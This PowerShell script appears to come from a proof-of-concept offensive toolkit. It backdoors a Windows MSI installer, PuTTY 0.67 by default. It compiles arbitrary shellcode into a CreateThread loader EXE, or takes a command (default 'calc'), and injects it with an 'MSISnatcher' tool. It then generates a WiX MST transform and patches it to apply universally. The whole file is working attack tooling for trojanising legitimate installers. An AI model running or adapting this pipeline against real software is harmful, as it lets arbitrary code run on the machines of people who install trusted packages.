param(
    [string]$Shellcode,
    [string]$TargetMsi,
    [string]$Command,
    [ValidateSet("auto","x64","x86")]
    [string]$Arch = "auto"
)

$ErrorActionPreference = "Stop"

# Resolve auto arch
if ($Arch -eq "auto") {
    if ($Shellcode -and (Split-Path $Shellcode -Leaf) -match '86') { $Arch = "x86" }
    else { $Arch = "x64" }
}
$baseDir = Split-Path -Parent (Split-Path -Parent (Split-Path -Parent $PSScriptRoot))
$pocDir = $PSScriptRoot
$buildDir = Join-Path $pocDir "build"

if (-not (Test-Path $buildDir)) { New-Item -ItemType Directory -Path $buildDir | Out-Null }

if (-not $TargetMsi) {
    $TargetMsi = Join-Path $baseDir "target\putty-0.67-installer.msi"
}

if (-not (Test-Path $TargetMsi)) {
    Write-Error "Target MSI not found: $TargetMsi - Run install.ps1 or target\download.ps1 first to download target MSI installers."
    exit 1
}

$snatcher  = Join-Path $baseDir "tools\MSISnatcher\msisnatcher.py"
$torch     = Join-Path $baseDir "tools\wix\torch.exe"
$universal = Join-Path $baseDir "tools\universal-mst\makeItUniversal.py"
$loader    = Join-Path $baseDir "loader\generateLoader.py"
$python    = "uv"

$originalMsi   = Join-Path $buildDir "original.msi"
$backdooredMsi = Join-Path $buildDir "backdoored.msi"
$mstOut        = Join-Path $buildDir "transform.mst"

# When -Shellcode is provided, build a loader EXE and use run-exe mode
$useRunExe = $false
if ($Shellcode) {
    if (-not [System.IO.Path]::IsPathRooted($Shellcode)) {
        $candidates = @((Join-Path $baseDir $Shellcode), (Join-Path $pocDir $Shellcode))
        $resolved = $candidates | Where-Object { Test-Path $_ } | Select-Object -First 1
        if ($resolved) { $Shellcode = $resolved }
    }
    if (-not (Test-Path $Shellcode)) {
        Write-Error "Shellcode file not found: $Shellcode"
        exit 1
    }
    $loaderExe = Join-Path $buildDir "loader.exe"
    Write-Host "`n[+] Building shellcode loader..." -ForegroundColor Green
    & $python run --project (Split-Path $loader) $loader $Shellcode -o $loaderExe -c $Arch -t createthread
    if (-not (Test-Path $loaderExe)) {
        Write-Error "generateLoader failed - no loader.exe produced."
        exit 1
    }
    $useRunExe = $true
} elseif (-not $Command) {
    $Command = "calc"
}

Write-Host "`n[+] Target MSI : $TargetMsi" -ForegroundColor Cyan
if ($useRunExe) { Write-Host "[+] Mode       : run-exe (embedded loader)" -ForegroundColor Cyan }
else { Write-Host "[+] Command    : $Command" -ForegroundColor Cyan }

# Step 1: Copy target MSI
Write-Host "`n[+] Step 1: Copying target MSI..." -ForegroundColor Green
Copy-Item $TargetMsi $originalMsi -Force

# Step 2: Backdoor MSI
if ($useRunExe) {
    Write-Host "`n[+] Step 2: Backdooring MSI with 'run-exe' attack..." -ForegroundColor Green
    & $python run --project (Split-Path $snatcher) $snatcher -i $originalMsi run-exe -1 $loaderExe $backdooredMsi
} else {
    Write-Host "`n[+] Step 2: Backdooring MSI with 'execute' attack (run command)..." -ForegroundColor Green
    & $python run --project (Split-Path $snatcher) $snatcher -i $originalMsi execute -1 $Command $backdooredMsi
}
if (-not (Test-Path $backdooredMsi)) {
    Write-Error "msisnatcher failed - no backdoored MSI produced."
    exit 1
}

# Step 3: Generate MST transform
Write-Host "`n[+] Step 3: Generating MST transform with torch.exe..." -ForegroundColor Green
& $torch $originalMsi $backdooredMsi -out $mstOut
if (-not (Test-Path $mstOut)) {
    Write-Error "torch.exe failed - no MST produced."
    exit 1
}

# Cleanup intermediate backdoored MSI
Remove-Item $backdooredMsi -Force -ErrorAction SilentlyContinue

# Step 4: Make MST universal
Write-Host "`n[+] Step 4: Patching MST to be universal..." -ForegroundColor Green
& $python run --project (Split-Path $universal) $universal $mstOut $mstOut

Write-Host "`n[+] Done!" -ForegroundColor Green
Write-Host "    Original MSI : $originalMsi" -ForegroundColor Yellow
Write-Host "    Transform    : $mstOut" -ForegroundColor Yellow
Write-Host "`n[*] To test: run.bat" -ForegroundColor Yellow
